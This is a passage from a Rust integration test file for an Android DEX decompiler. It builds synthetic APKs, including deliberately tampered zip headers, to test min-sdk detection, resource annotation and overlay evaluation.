        Some("1")
    );

    // 4. Malformed AndroidManifest.xml falls back cleanly to default min-sdk = 1 with zero error.
    let bad_apk = scratch.join("bad-manifest.apk");
    std::fs::write(
        &bad_apk,
        stored_zip(&[
            (b"AndroidManifest.xml", b"not-valid-axml"),
            (b"classes.dex", &dex_bytes),
        ]),
    )
    .unwrap();
    let out_bad = scratch.join("out-bad");
    let run_bad = dexrs([
        "export",
        bad_apk.to_str().unwrap(),
        "-o",
        out_bad.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_bad.code, 0, "stderr: {}", run_bad.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_bad.join("report.json")).as_deref(),
        Some("1")
    );

    // 5. Raw .dex input leaves min-sdk at default 1 with zero error.
    let raw_dex = fixtures_dir().join("java-arith.dex");
    let out_dex = scratch.join("out-raw-dex");
    let run_dex = dexrs([
        "export",
        raw_dex.to_str().unwrap(),
        "-o",
        out_dex.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_dex.code, 0, "stderr: {}", run_dex.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_dex.join("report.json")).as_deref(),
        Some("1")
    );

    // 6. `dexrs decompile` runs cleanly with manifest auto-detection as well.
    let run_decompile = dexrs([
        "decompile",
        apk_s,
        "--class",
        "fx.java.arith.Arith",
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_decompile.code, 0, "stderr: {}", run_decompile.stderr);
    assert!(
        run_decompile.stdout.contains("public class Arith"),
        "{}",
        run_decompile.stdout
    );
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
struct ZipEntrySpec<'a> {
    name: &'a [u8],
    data: &'a [u8],
    method: u16,
    compressed_size: Option<u32>,
    uncompressed_size: Option<u32>,
    extra: &'a [u8],
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
fn custom_zip(entries: &[ZipEntrySpec<'_>]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for spec in entries {
        let offset = u32::try_from(out.len()).unwrap();
        let crc = dexrs_container::crc32(spec.data);
        let actual_size = u32::try_from(spec.data.len()).unwrap();
        let compressed = spec.compressed_size.unwrap_or(actual_size);
        let uncompressed = spec.uncompressed_size.unwrap_or(actual_size);
        let name_len = u16::try_from(spec.name.len()).unwrap();
        let extra_len = u16::try_from(spec.extra.len()).unwrap();

        out.extend(0x0403_4B50u32.to_le_bytes());
        for v in [20u16, 0, spec.method, 0, 0x21] {
            out.extend(v.to_le_bytes());
        }
        for v in [crc, compressed, uncompressed] {
            out.extend(v.to_le_bytes());
        }
        out.extend(name_len.to_le_bytes());
        out.extend(extra_len.to_le_bytes());
        out.extend_from_slice(spec.name);
        out.extend_from_slice(spec.extra);
        out.extend_from_slice(spec.data);

        central.extend(0x0201_4B50u32.to_le_bytes());
        for v in [20u16, 20, 0, spec.method, 0, 0x21] {
            central.extend(v.to_le_bytes());
        }
        for v in [crc, compressed, uncompressed] {
            central.extend(v.to_le_bytes());
        }
        for v in [name_len, 0, 0, 0, 0] {
            central.extend(v.to_le_bytes());
        }
        central.extend(0u32.to_le_bytes());
        central.extend(offset.to_le_bytes());
        central.extend_from_slice(spec.name);
    }
    let cd_offset = u32::try_from(out.len()).unwrap();
    let cd_size = u32::try_from(central.len()).unwrap();
    let count = u16::try_from(entries.len()).unwrap();
    out.extend_from_slice(&central);
    out.extend(0x0605_4B50u32.to_le_bytes());
    for v in [0u16, 0, count, count] {
        out.extend(v.to_le_bytes());
    }
    out.extend(cd_size.to_le_bytes());
    out.extend(cd_offset.to_le_bytes());
    out.extend(0u16.to_le_bytes());
    out
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
#[test]
fn export_preserves_explicit_min_sdk_one_across_flag_values_and_library_api() {
    let dex_bytes = std::fs::read(fixtures_dir().join("java-arith.dex")).unwrap();
    let manifest_bytes = build_synthetic_min_sdk_axml(21);
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-cli-explicit-min-sdk");
    let apk_path = scratch.join("min21.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"AndroidManifest.xml", &manifest_bytes),
            (b"classes.dex", &dex_bytes),
        ]),
    )
    .unwrap();

    // 1. CLI invocation with `-o -P -P string-decrypt.min-sdk=1`: the `-P` output directory
    // name must NOT confuse option tracking; explicit `min-sdk=1` must win over manifest 21.
    let output = Command::new(env!("CARGO_BIN_EXE_dexrs"))
        .current_dir(scratch.path())
        .args([
            "export",
            apk_path.to_str().unwrap(),
            "-o",
            "-P",
            "-P",
            "string-decrypt.min-sdk=1",
            "--plugins",
            "string-decrypt",
            "--no-jdk-helper",
            "--no-progress",
        ])
        .env(
            "XDG_CACHE_HOME",
            Path::new(env!("CARGO_TARGET_TMPDIR")).join("xdg-cache"),
        )
        .output()
        .unwrap();
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert_eq!(output.status.code(), Some(0), "stderr: {stderr}");
    assert_eq!(
        report_string_decrypt_min_sdk(&scratch.join("-P/report.json")).as_deref(),
        Some("1")
    );

    // 2. Programmatic library API call with `PluginOptions::set(..., "min-sdk", "1")` (zero
    // process CLI flags) also preserves explicit `min-sdk = 1`.
    let out_explicit_lib = scratch.join("out-explicit-lib");
    let mut plugins_explicit = dexrs::plugins::resolve(
        &["string-decrypt".to_owned()],
        &["string-decrypt.min-sdk=1".to_owned()],
    )
    .unwrap();
    assert!(plugins_explicit.is_explicit("string-decrypt", "min-sdk"));
    let mut args_explicit = dexrs::commands::ExportArgs::new(&apk_path, &out_explicit_lib);
    args_explicit.plugins = plugins_explicit.clone();
    args_explicit.jdk = dexrs::jdkhelper::JdkChoice::Off;
    args_explicit.no_progress = true;
    let mut sink = Vec::new();
    dexrs::commands::export(&args_explicit, &mut sink).unwrap();
    assert_eq!(
        report_string_decrypt_min_sdk(&out_explicit_lib.join("report.json")).as_deref(),
        Some("1")
    );

    // 3. Direct `PluginOptions::set` (via `set` rather than `resolve`) behaves identically,
    // while defaults-only `PluginOptions` infers manifest's 21.
    plugins_explicit
        .set(&dexrs_deobf::PLUGIN, "min-sdk", "1")
        .unwrap();
    assert!(plugins_explicit.is_explicit("string-decrypt", "min-sdk"));

    let out_default_lib = scratch.join("out-default-lib");
    let plugins_default = dexrs::plugins::resolve(&["string-decrypt".to_owned()], &[]).unwrap();
    assert!(!plugins_default.is_explicit("string-decrypt", "min-sdk"));
    let mut args_default = dexrs::commands::ExportArgs::new(&apk_path, &out_default_lib);
    args_default.plugins = plugins_default;
    args_default.jdk = dexrs::jdkhelper::JdkChoice::Off;
    args_default.no_progress = true;
    sink.clear();
    dexrs::commands::export(&args_default, &mut sink).unwrap();
    assert_eq!(
        report_string_decrypt_min_sdk(&out_default_lib.join("report.json")).as_deref(),
        Some("21")
    );
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
#[test]
fn export_recovers_min_sdk_from_tampered_np_manager_zip_manifest() {
    let dex_bytes = std::fs::read(fixtures_dir().join("java-arith.dex")).unwrap();
    let manifest_bytes = build_synthetic_min_sdk_axml(23);
    assert_eq!(
        dexrs_server::axml::parse_axml(&manifest_bytes)
            .unwrap()
            .min_sdk,
        Some(23)
    );

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-cli-tampered-manifest");

    // 1. NP-Manager-style APK: AndroidManifest.xml has garbage compression method 33644 and a
    // bogus compressed_size larger than the entire file, while storing raw uncompressed binary
    // AXML (with an LFH extra field too, exercising `lfh_off + 30 + name_len + extra_len`).
    let tampered_apk = scratch.join("tampered-min23.apk");
    let tampered_bytes = custom_zip(&[
        ZipEntrySpec {
            name: b"AndroidManifest.xml",
            data: &manifest_bytes,
            method: 33644,
            compressed_size: Some(0x00FF_FFFF),
            uncompressed_size: None,
            extra: b"NPEXTRA!",
        },
        ZipEntrySpec {
            name: b"classes.dex",
            data: &dex_bytes,
            method: 0,
            compressed_size: None,
            uncompressed_size: None,
            extra: b"",
        },
    ]);
    std::fs::write(&tampered_apk, &tampered_bytes).unwrap();

    // Confirm standard `ZipEntry::read_within` fails so the fallback path is genuinely exercised.
    let artifact = dexrs_container::Artifact::open(&tampered_apk).unwrap();
    let entry = artifact
        .zip()
        .unwrap()
        .find(b"AndroidManifest.xml")
        .unwrap()
        .unwrap();
    let mut budget = 4 * 1024 * 1024;
    assert!(entry.read_within(&mut budget).is_err());

    let out_tampered = scratch.join("out-tampered");
    let run = dexrs([
        "export",
        tampered_apk.to_str().unwrap(),
        "-o",
        out_tampered.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_tampered.join("report.json")).as_deref(),
        Some("23")
    );

    // 2. Explicit `-P string-decrypt.min-sdk=1` still wins even on the tampered APK.
    let out_tampered_explicit = scratch.join("out-tampered-explicit");
    let run_explicit = dexrs([
        "export",
        tampered_apk.to_str().unwrap(),
        "-o",
        out_tampered_explicit.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "-P",
        "string-decrypt.min-sdk=1",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_explicit.code, 0, "stderr: {}", run_explicit.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_tampered_explicit.join("report.json")).as_deref(),
        Some("1")
    );

    // 3. Tampered compression method with non-AXML payload or out-of-bounds uncompressed_size
    // (> 4 MiB) falls back cleanly to default min-sdk = 1 with zero panic or error.
    let corrupt_apk = scratch.join("tampered-corrupt.apk");
    std::fs::write(
        &corrupt_apk,
        custom_zip(&[
            ZipEntrySpec {
                name: b"AndroidManifest.xml",
                data: b"not-binary-axml-payload",
                method: 28995,
                compressed_size: Some(999_999),
                uncompressed_size: None,
                extra: b"",
            },
            ZipEntrySpec {
                name: b"classes.dex",
                data: &dex_bytes,
                method: 0,
                compressed_size: None,
                uncompressed_size: None,
                extra: b"",
            },
        ]),
    )
    .unwrap();
    let out_corrupt = scratch.join("out-corrupt");
    let run_corrupt = dexrs([
        "export",
        corrupt_apk.to_str().unwrap(),
        "-o",
        out_corrupt.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_corrupt.code, 0, "stderr: {}", run_corrupt.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_corrupt.join("report.json")).as_deref(),
        Some("1")
    );

    let huge_apk = scratch.join("tampered-huge.apk");
    std::fs::write(
        &huge_apk,
        custom_zip(&[
            ZipEntrySpec {
                name: b"AndroidManifest.xml",
                data: &manifest_bytes,
                method: 60746,
                compressed_size: Some(0x1234_5678),
                uncompressed_size: Some(5 * 1024 * 1024),
                extra: b"",
            },
            ZipEntrySpec {
                name: b"classes.dex",
                data: &dex_bytes,
                method: 0,
                compressed_size: None,
                uncompressed_size: None,
                extra: b"",
            },
        ]),
    )
    .unwrap();
    let out_huge = scratch.join("out-huge");
    let run_huge = dexrs([
        "export",
        huge_apk.to_str().unwrap(),
        "-o",
        out_huge.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_huge.code, 0, "stderr: {}", run_huge.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_huge.join("report.json")).as_deref(),
        Some("1")
    );
}

#[cfg(any(feature = "server", feature = "vm"))]
fn encode_uleb128(mut v: u32, out: &mut Vec<u8>) {
    loop {
        let mut b = (v & 0x7F) as u8;
        v >>= 7;
        if v != 0 {
            b |= 0x80;
        }
        out.push(b);
        if v == 0 {
            break;
        }
    }
}

#[cfg(any(feature = "server", feature = "vm"))]
fn build_single_int_return_dex(value: u32) -> Vec<u8> {
    let strings = [
        "I",
        "Lcom/example/ResUser;",
        "Ljava/lang/Object;",
        "getKeyId",
    ];
    let mut buf = vec![0u8; 0x70];

    let string_ids_off = buf.len() as u32;
    buf.resize(buf.len() + strings.len() * 4, 0);

    let type_ids_off = buf.len() as u32;
    for i in 0u32..3 {
        buf.extend_from_slice(&i.to_le_bytes());
    }

    let proto_ids_off = buf.len() as u32;
    buf.extend_from_slice(&0u32.to_le_bytes()); // shorty_idx = "I"
    buf.extend_from_slice(&0u32.to_le_bytes()); // return_type_idx = "I"
    buf.extend_from_slice(&0u32.to_le_bytes()); // parameters_off = 0

    let method_ids_off = buf.len() as u32;
    buf.extend_from_slice(&1u16.to_le_bytes()); // class_idx = Lcom/example/ResUser;
    buf.extend_from_slice(&0u16.to_le_bytes()); // proto_idx = ()I
    buf.extend_from_slice(&3u32.to_le_bytes()); // name_idx = "getKeyId"

    let class_defs_off = buf.len() as u32;
    buf.resize(buf.len() + 32, 0);

    let data_off = buf.len() as u32;

    // Code item (4-byte aligned): `const v0, value; return v0`
    while buf.len() % 4 != 0 {
        buf.push(0);
    }
    let code_off = buf.len() as u32;
    buf.extend_from_slice(&1u16.to_le_bytes()); // registers_size
    buf.extend_from_slice(&0u16.to_le_bytes()); // ins_size
    buf.extend_from_slice(&0u16.to_le_bytes()); // outs_size
    buf.extend_from_slice(&0u16.to_le_bytes()); // tries_size
    buf.extend_from_slice(&0u32.to_le_bytes()); // debug_info_off
    buf.extend_from_slice(&4u32.to_le_bytes()); // insns_size = 4 code units
    buf.extend_from_slice(&0x0014u16.to_le_bytes()); // const v0, #+BBBBBBBB
    buf.extend_from_slice(&((value & 0xFFFF) as u16).to_le_bytes());
    buf.extend_from_slice(&((value >> 16) as u16).to_le_bytes());
    buf.extend_from_slice(&0x000Fu16.to_le_bytes()); // return v0

    // String data items
    let string_data_off = buf.len() as u32;
    for (idx, s) in strings.iter().enumerate() {
        let off = buf.len() as u32;
        let slot = (string_ids_off as usize) + idx * 4;
        buf[slot..slot + 4].copy_from_slice(&off.to_le_bytes());
        encode_uleb128(s.len() as u32, &mut buf);
        buf.extend_from_slice(s.as_bytes());
        buf.push(0);
    }

    // Class data item
    let class_data_off = buf.len() as u32;
    encode_uleb128(0, &mut buf); // static_fields_size
    encode_uleb128(0, &mut buf); // instance_fields_size
    encode_uleb128(1, &mut buf); // direct_methods_size
    encode_uleb128(0, &mut buf); // virtual_methods_size
    encode_uleb128(0, &mut buf); // method_idx_diff = 0
    encode_uleb128(0x0009, &mut buf); // ACC_PUBLIC | ACC_STATIC
    encode_uleb128(code_off, &mut buf);

    // Fill class_def[0]
    let cd = class_defs_off as usize;
    buf[cd..cd + 4].copy_from_slice(&1u32.to_le_bytes()); // class_idx
    buf[cd + 4..cd + 8].copy_from_slice(&0x0001u32.to_le_bytes()); // ACC_PUBLIC
    buf[cd + 8..cd + 12].copy_from_slice(&2u32.to_le_bytes()); // superclass_idx = Object
    buf[cd + 12..cd + 16].copy_from_slice(&0u32.to_le_bytes()); // interfaces_off
    buf[cd + 16..cd + 20].copy_from_slice(&0xFFFF_FFFFu32.to_le_bytes()); // source_file_idx
    buf[cd + 20..cd + 24].copy_from_slice(&0u32.to_le_bytes()); // annotations_off
    buf[cd + 24..cd + 28].copy_from_slice(&class_data_off.to_le_bytes());
    buf[cd + 28..cd + 32].copy_from_slice(&0u32.to_le_bytes()); // static_values_off

    // Map list (4-byte aligned)
    while buf.len() % 4 != 0 {
        buf.push(0);
    }
    let map_off = buf.len() as u32;
    let map_items: &[(u16, u32, u32)] = &[
        (0x0000, 1, 0),                                  // HEADER_ITEM
        (0x0001, strings.len() as u32, string_ids_off),  // STRING_ID_ITEM
        (0x0002, 3, type_ids_off),                       // TYPE_ID_ITEM
        (0x0003, 1, proto_ids_off),                      // PROTO_ID_ITEM
        (0x0005, 1, method_ids_off),                     // METHOD_ID_ITEM
        (0x0006, 1, class_defs_off),                     // CLASS_DEF_ITEM
        (0x2001, 1, code_off),                           // CODE_ITEM
        (0x2002, strings.len() as u32, string_data_off), // STRING_DATA_ITEM
        (0x2000, 1, class_data_off),                     // CLASS_DATA_ITEM
        (0x1000, 1, map_off),                            // MAP_LIST
    ];
    buf.extend_from_slice(&(map_items.len() as u32).to_le_bytes());
    for &(ty, size, off) in map_items {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
        buf.extend_from_slice(&off.to_le_bytes());
    }

    let file_size = buf.len() as u32;
    let data_size = file_size - data_off;

    // Header
    buf[0..8].copy_from_slice(b"dex\n035\0");
    buf[32..36].copy_from_slice(&file_size.to_le_bytes());
    buf[36..40].copy_from_slice(&0x70u32.to_le_bytes());
    buf[40..44].copy_from_slice(&0x1234_5678u32.to_le_bytes());
    buf[52..56].copy_from_slice(&map_off.to_le_bytes());
    buf[56..60].copy_from_slice(&(strings.len() as u32).to_le_bytes());
    buf[60..64].copy_from_slice(&string_ids_off.to_le_bytes());
    buf[64..68].copy_from_slice(&3u32.to_le_bytes());
    buf[68..72].copy_from_slice(&type_ids_off.to_le_bytes());
    buf[72..76].copy_from_slice(&1u32.to_le_bytes());
    buf[76..80].copy_from_slice(&proto_ids_off.to_le_bytes());
    buf[88..92].copy_from_slice(&1u32.to_le_bytes());
    buf[92..96].copy_from_slice(&method_ids_off.to_le_bytes());
    buf[96..100].copy_from_slice(&1u32.to_le_bytes());
    buf[100..104].copy_from_slice(&class_defs_off.to_le_bytes());
    buf[104..108].copy_from_slice(&data_size.to_le_bytes());
    buf[108..112].copy_from_slice(&data_off.to_le_bytes());

    // Adler-32 checksum over buf[12..]
    let mut a: u32 = 1;
    let mut b: u32 = 0;
    for &byte in &buf[12..] {
        a = (a + u32::from(byte)) % 65521;
        b = (b + a) % 65521;
    }
    let checksum = (b << 16) | a;
    buf[8..12].copy_from_slice(&checksum.to_le_bytes());
    buf
}

#[cfg(feature = "server")]
fn build_single_string_arsc(package: &str, key_name: &str, value: &str) -> Vec<u8> {
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_TABLE_TYPE: u16 = 0x0002;
    const RES_TABLE_PACKAGE_TYPE: u16 = 0x0200;
    const RES_TABLE_TYPE_TYPE: u16 = 0x0201;
    const TYPE_STRING: u8 = 0x03;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    fn utf16_pool(items: &[&str]) -> Vec<u8> {
        let mut offsets = Vec::with_capacity(items.len());
        let mut data = Vec::new();
        for s in items {
            offsets.push(data.len() as u32);
            let units: Vec<u16> = s.encode_utf16().collect();
            data.extend_from_slice(&(units.len() as u16).to_le_bytes());
            for u in units {
                data.extend_from_slice(&u.to_le_bytes());
            }
            data.extend_from_slice(&0u16.to_le_bytes());
        }
        while data.len() % 4 != 0 {
            data.push(0);
        }
        let hdr: u16 = 28;
        let strings_start = u32::from(hdr) + (items.len() as u32) * 4;
        let total = strings_start + data.len() as u32;
        let mut out = Vec::with_capacity(total as usize);
        push_hdr(&mut out, RES_STRING_POOL_TYPE, hdr, total);
        out.extend_from_slice(&(items.len() as u32).to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes()); // style_count
        out.extend_from_slice(&0u32.to_le_bytes()); // flags (UTF-16)
        out.extend_from_slice(&strings_start.to_le_bytes());
        out.extend_from_slice(&0u32.to_le_bytes()); // styles_start
        for off in offsets {
            out.extend_from_slice(&off.to_le_bytes());
        }
        out.extend_from_slice(&data);
        out
    }

    let global_pool = utf16_pool(&[value]);
    let type_pool = utf16_pool(&["string"]);
    let key_pool = utf16_pool(&[key_name]);

    let mut config_bytes = vec![0u8; 48];
    config_bytes[0..4].copy_from_slice(&48u32.to_le_bytes());
    let type_hdr = (20 + config_bytes.len()) as u16;
    let entries_start = u32::from(type_hdr) + 4;
    let type_total = entries_start + 16;
    let mut type_chunk = Vec::with_capacity(type_total as usize);
    push_hdr(&mut type_chunk, RES_TABLE_TYPE_TYPE, type_hdr, type_total);
    type_chunk.push(1); // type_id = 1 -> 0x7f010000
    type_chunk.push(0); // flags
    type_chunk.extend_from_slice(&0u16.to_le_bytes());
    type_chunk.extend_from_slice(&1u32.to_le_bytes()); // entry_count
    type_chunk.extend_from_slice(&entries_start.to_le_bytes());
    type_chunk.extend_from_slice(&config_bytes);
    type_chunk.extend_from_slice(&0u32.to_le_bytes()); // entry[0] offset = 0
    type_chunk.extend_from_slice(&8u16.to_le_bytes()); // entry.size
    type_chunk.extend_from_slice(&0u16.to_le_bytes()); // entry.flags
    type_chunk.extend_from_slice(&0u32.to_le_bytes()); // entry.key = 0
    type_chunk.extend_from_slice(&8u16.to_le_bytes()); // Res_value.size
    type_chunk.push(0);
    type_chunk.push(TYPE_STRING);
    type_chunk.extend_from_slice(&0u32.to_le_bytes()); // global_pool[0]

    let pkg_hdr: u16 = 288;
    let type_strings_off = u32::from(pkg_hdr);
    let key_strings_off = type_strings_off + type_pool.len() as u32;
    let pkg_total = key_strings_off + key_pool.len() as u32 + type_chunk.len() as u32;
    let mut pkg_chunk = Vec::with_capacity(pkg_total as usize);
    push_hdr(&mut pkg_chunk, RES_TABLE_PACKAGE_TYPE, pkg_hdr, pkg_total);
    pkg_chunk.extend_from_slice(&0x7fu32.to_le_bytes());
    let mut name_units = [0u16; 128];
    for (dst, u) in name_units.iter_mut().zip(package.encode_utf16()) {
        *dst = u;
    }
    for u in name_units {
        pkg_chunk.extend_from_slice(&u.to_le_bytes());
    }
    pkg_chunk.extend_from_slice(&type_strings_off.to_le_bytes());
    pkg_chunk.extend_from_slice(&1u32.to_le_bytes());
    pkg_chunk.extend_from_slice(&key_strings_off.to_le_bytes());
    pkg_chunk.extend_from_slice(&1u32.to_le_bytes());
    pkg_chunk.extend_from_slice(&0u32.to_le_bytes());
    pkg_chunk.extend_from_slice(&type_pool);
    pkg_chunk.extend_from_slice(&key_pool);
    pkg_chunk.extend_from_slice(&type_chunk);

    let table_total = (12 + global_pool.len() + pkg_chunk.len()) as u32;
    let mut table = Vec::with_capacity(table_total as usize);
    push_hdr(&mut table, RES_TABLE_TYPE, 12, table_total);
    table.extend_from_slice(&1u32.to_le_bytes());
    table.extend_from_slice(&global_pool);
    table.extend_from_slice(&pkg_chunk);
    table
}

#[cfg(feature = "server")]
#[test]
fn decompile_and_export_resolve_resources_java_and_kotlin() {
    let dex_bytes = build_single_int_return_dex(0x7f01_0000);
    let arsc_bytes = build_single_string_arsc("com.example.app", "api_key", "hello");
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-cli-resolve-resources");
    let apk_path = scratch.join("res-demo.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"resources.arsc", &arsc_bytes),
        ]),
    )
    .unwrap();
    let apk_s = apk_path.to_str().unwrap();

    // 1. Default Java decompile (without --resolve-resources): no resource comment.
    let java_plain = dexrs(["decompile", apk_s, "--class", "com.example.ResUser"]);
    assert_eq!(java_plain.code, 0, "stderr: {}", java_plain.stderr);
    assert!(
        !java_plain.stdout.contains("R.string.api_key"),
        "{}",
        java_plain.stdout
    );
    assert!(
        java_plain.stdout.contains("return 2130771968;"),
        "{}",
        java_plain.stdout
    );

    // 2. Java decompile with --resolve-resources: annotated in hex with string preview.
    let java_res = dexrs([
        "decompile",
        apk_s,
        "--class",
        "com.example.ResUser",
        "--resolve-resources",
    ]);
    assert_eq!(java_res.code, 0, "stderr: {}", java_res.stderr);
    assert!(
        java_res
            .stdout
            .contains("0x7f010000 /* R.string.api_key = \"hello\" */"),
        "{}",
        java_res.stdout
    );

    // 3. Kotlin decompile with --resolve-resources (--kotlin-stripped=all recovers Kotlin).
    let kt_res = dexrs([
        "decompile",
        apk_s,
        "--class",
        "com.example.ResUser",
        "--target",
        "kotlin",
        "--kotlin-stripped=all",
        "--resolve-resources",
    ]);
    assert_eq!(kt_res.code, 0, "stderr: {}", kt_res.stderr);
    assert!(
        kt_res
            .stdout
            .contains("0x7f010000 /* R.string.api_key = \"hello\" */"),
        "{}",
        kt_res.stdout
    );

    // 4. Kotlin decompile without --resolve-resources: no resource comment.
    let kt_plain = dexrs([
        "decompile",
        apk_s,
        "--class",
        "com.example.ResUser",
        "--target",
        "kotlin",
        "--kotlin-stripped=all",
    ]);
    assert_eq!(kt_plain.code, 0, "stderr: {}", kt_plain.stderr);
    assert!(
        !kt_plain.stdout.contains("R.string.api_key"),
        "{}",
        kt_plain.stdout
    );

    // 5. Export with --resolve-resources writes annotated source to disk.
    let out_dir = scratch.join("exported");
    let exp = dexrs([
        "export",
        apk_s,
        "-o",
        out_dir.to_str().unwrap(),
        "--resolve-resources",
        "--no-progress",
    ]);
    assert_eq!(exp.code, 0, "stderr: {}", exp.stderr);
    let exported_java = std::fs::read_to_string(out_dir.join("com/example/ResUser.java")).unwrap();
    assert!(
        exported_java.contains("0x7f010000 /* R.string.api_key = \"hello\" */"),
        "{exported_java}"
    );
}

// ---------------------------------------------------------------------------
// Wave 11A-3: non-mutating overlays (.dex & .java), --wire, silent logging,
// missing_env diagnostics, and pure-Rust CRC32 + MD5 without JVM helper
// ---------------------------------------------------------------------------

#[cfg(feature = "vm")]
fn find_test_d8() -> Option<PathBuf> {
    if let Some(paths) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&paths) {
            let cand = dir.join("d8");
            if cand.is_file() {
                return Some(cand);
            }
        }
    }
    if let Some(home) = std::env::var_os("HOME") {
        let cand = PathBuf::from(home).join(".local/bin/d8");
        if cand.is_file() {
            return Some(cand);
        }
    }
    for var in ["ANDROID_SDK_ROOT", "ANDROID_HOME"] {
        if let Some(root) = std::env::var_os(var) {
            let bt = PathBuf::from(root).join("build-tools");
            if let Ok(entries) = std::fs::read_dir(&bt) {
                let mut found: Vec<PathBuf> = entries
                    .flatten()
                    .map(|e| e.path().join("d8"))
                    .filter(|p| p.is_file())
                    .collect();
                found.sort();
                if let Some(last) = found.pop() {
                    return Some(last);
                }
            }
        }
    }
    None
}

#[cfg(feature = "vm")]
fn find_test_android_jar() -> Option<PathBuf> {
    for var in ["ANDROID_SDK_ROOT", "ANDROID_HOME"] {
        if let Some(root) = std::env::var_os(var) {
            let platforms = PathBuf::from(root).join("platforms");
            if let Ok(entries) = std::fs::read_dir(&platforms) {
                let mut found: Vec<PathBuf> = entries
                    .flatten()
                    .map(|e| e.path().join("android.jar"))
                    .filter(|p| p.is_file())
                    .collect();
                found.sort();
                if let Some(last) = found.pop() {
                    return Some(last);
                }
            }
        }
    }
    None
}

#[cfg(feature = "vm")]
fn collect_test_classes(dir: &Path, out: &mut Vec<PathBuf>) {
    for e in std::fs::read_dir(dir).unwrap().flatten() {
        let p = e.path();
        if p.is_dir() {
            collect_test_classes(&p, out);
        } else if p.extension().and_then(OsStr::to_str) == Some("class") {
            out.push(p);
        }
    }
}

#[cfg(feature = "vm")]
fn compile_java_to_dex(
    scratch: &dexrs_testkit::ScratchDir,
    subdir: &str,
    filename: &str,
    source: &str,
) -> Option<PathBuf> {
    let d8 = find_test_d8()?;
    let javac_ok = Command::new("javac")
        .arg("-version")
        .output()
        .is_ok_and(|o| o.status.success());
    if !javac_ok {
        return None;
    }
    let work = scratch.join(subdir);
    let src_dir = work.join("src");
    let cls_dir = work.join("cls");
    let dex_dir = work.join("dex");
    std::fs::create_dir_all(&src_dir).unwrap();
    std::fs::create_dir_all(&cls_dir).unwrap();
    std::fs::create_dir_all(&dex_dir).unwrap();
    let java_path = src_dir.join(filename);
    std::fs::write(&java_path, source).unwrap();

    let mut jc = Command::new("javac");
    jc.args(["--release", "11"]);
    if let Some(jar) = find_test_android_jar() {
        jc.arg("-cp").arg(jar);
    }
    let out = jc.arg("-d").arg(&cls_dir).arg(&java_path).output().unwrap();
    assert!(
        out.status.success(),
        "javac failed for {filename}: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let mut classes = Vec::new();
    collect_test_classes(&cls_dir, &mut classes);
    classes.sort();
    let d8_out = Command::new(&d8)
        .args(["--min-api", "21", "--output"])
        .arg(&dex_dir)
        .args(&classes)
        .output()
        .unwrap();
    assert!(
        d8_out.status.success(),
        "d8 failed for {filename}: {}",
        String::from_utf8_lossy(&d8_out.stderr)
    );
    let dex_path = dex_dir.join("classes.dex");
    assert!(dex_path.is_file());
    Some(dex_path)
}

#[cfg(feature = "vm")]
#[test]
fn eval_overlay_dex_and_wire_redirects_without_mutating_original() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-overlay-dex");
    let Some(target_dex) = compile_java_to_dex(
        &scratch,
        "target",
        "Target.java",
        r#"
package target;
public class Target {
    public static int bad() {
        throw new RuntimeException("unwired");
    }
    public static int run() {
        return bad() + 1;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let Some(overlay_dex) = compile_java_to_dex(
        &scratch,
        "overlay",
        "Hook.java",
        r"
package probe;
public class Hook {
    public static int good() {
        return 41;
    }
}
",
    ) else {
        return;
    };

    let original_bytes = std::fs::read(&target_dex).unwrap();

    let run = dexrs([
        "eval",
        target_dex.to_str().unwrap(),
        "--overlay",
        overlay_dex.to_str().unwrap(),
        "--wire",
        "Ltarget/Target;->bad()I=Lprobe/Hook;->good()I",
        "--method",
        "Ltarget/Target;->run()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
